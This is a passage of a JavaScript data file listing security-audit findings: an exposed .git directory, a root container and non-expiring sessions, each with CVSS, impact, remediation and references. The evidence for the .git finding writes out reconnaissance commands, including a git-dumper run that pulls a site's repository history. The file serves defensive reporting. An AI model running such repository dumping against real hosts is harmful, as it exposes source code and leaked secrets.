    remediation: 'Block dotfiles at the proxy, remove VCS metadata from deploy artefacts and rotate any secret found in history.',
    evidence: `GET /.git/config → 200
GET /.git/HEAD → ref: refs/heads/main

$ git-dumper https://host/.git ./dump  → 412 commits`,
    refs: [['OWASP · Information Exposure', 'https://owasp.org/www-community/vulnerabilities/Information_exposure_through_query_strings_in_url'], ['CWE-538', 'https://cwe.mitre.org/data/definitions/538.html']],
  },
  {
    title: 'Container runs as root',
    category: 'Misconfiguration',
    cwe: 'CWE-250',
    cvss: 6.8,
    vector: 'CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N',
    impact: 'A compromised process keeps root inside the container and can escape via mounted volumes or host paths.',
    remediation: 'Set a non-root USER in the image, drop all capabilities, enable a read-only root filesystem and enforce Pod Security Standards.',
    evidence: `kubectl exec deploy/api -- id
uid=0(root) gid=0(root) groups=0(root)

securityContext: {}   ← no runAsNonRoot`,
    refs: [['OWASP · Docker Security', 'https://cheatsheetseries.owasp.org/cheatsheets/Docker_Security_Cheat_Sheet.html'], ['CWE-250', 'https://cwe.mitre.org/data/definitions/250.html']],
  },
  {
    title: 'Idle sessions never expire',
    category: 'Session Management',
    cwe: 'CWE-613',
    cvss: 5.4,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:L/A:N',
    impact: 'Shared workstations keep authenticated sessions open indefinitely, and tokens are not invalidated on logout.',
    remediation: 'Enforce a 30-minute idle timeout and a 12-hour absolute lifetime, rotate session ids on login and revoke on logout.',
    evidence: `Set-Cookie: SESSION=…; Max-Age=31536000; Secure; HttpOnly
POST /logout → 302  (server-side session still valid)`,
    refs: [['Session Management Cheat Sheet', `${CHEATSHEET}/Session_Management_Cheat_Sheet.html`], ['CWE-613', 'https://cwe.mitre.org/data/definitions/613.html']],
  },
];
